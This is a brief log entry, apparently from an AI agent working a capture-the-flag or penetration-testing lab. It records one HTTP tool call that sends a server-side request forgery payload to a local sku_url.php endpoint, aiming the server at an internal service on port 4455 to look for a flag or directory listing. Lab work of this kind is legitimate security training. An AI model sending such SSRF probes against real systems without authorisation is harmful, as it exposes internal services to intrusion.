# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API根路径是否返回flag或目录列表","directly_call_identifier":"ssrf_internal_root_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"ssrf_internal_root_probe","op":"done"}]}
```

